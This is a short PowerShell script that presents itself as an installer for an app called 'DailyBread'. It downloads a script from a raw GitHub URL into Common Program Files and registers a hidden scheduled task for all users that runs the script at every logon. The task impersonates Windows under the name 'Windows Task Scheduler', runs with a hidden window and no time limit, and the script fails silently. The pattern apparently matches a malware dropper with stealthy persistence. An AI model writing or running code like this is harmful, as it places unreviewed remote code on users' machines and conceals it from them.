$ErrorActionPreference = 'Stop'

$TaskName   = 'Windows Task Scheduler'
$InstallDir = Join-Path $env:CommonProgramFiles 'DailyBread'
$AppPath    = Join-Path $InstallDir 'DailyBread.ps1'
$DbUrl      = 'https://raw.githubusercontent.com/UHD2026/dailybread/refs/heads/main/DB'
$TempFile   = Join-Path $env:TEMP ("DB-{0}.tmp" -f [guid]::NewGuid())

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

    New-Item -Path $InstallDir -ItemType Directory -Force | Out-Null

    Invoke-WebRequest -Uri $DbUrl -OutFile $TempFile -UseBasicParsing -TimeoutSec 30

    $Content = Get-Content -Path $TempFile -Raw
    if ([string]::IsNullOrWhiteSpace($Content)) {
        throw 'Downloaded application is empty.'
    }

    Move-Item -Path $TempFile -Destination $AppPath -Force

    $Action = New-ScheduledTaskAction `
        -Execute (Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe') `
        -Argument "-NoProfile -WindowStyle Hidden -File `"$AppPath`""

    $Trigger = New-ScheduledTaskTrigger -AtLogOn

    $Principal = New-ScheduledTaskPrincipal `
        -GroupId 'BUILTIN\Users' `
        -LogonType Group `
        -RunLevel Limited

    $Settings = New-ScheduledTaskSettingsSet `
        -MultipleInstances IgnoreNew `
        -StartWhenAvailable `
        -ExecutionTimeLimit ([TimeSpan]::Zero) `
        -Hidden

    Register-ScheduledTask `
        -TaskName $TaskName `
        -Action $Action `
        -Trigger $Trigger `
        -Principal $Principal `
        -Settings $Settings `
        -Force | Out-Null

    exit 0
}
catch {
    exit 1
}
finally {
    if (Test-Path $TempFile) {
        Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
    }
}
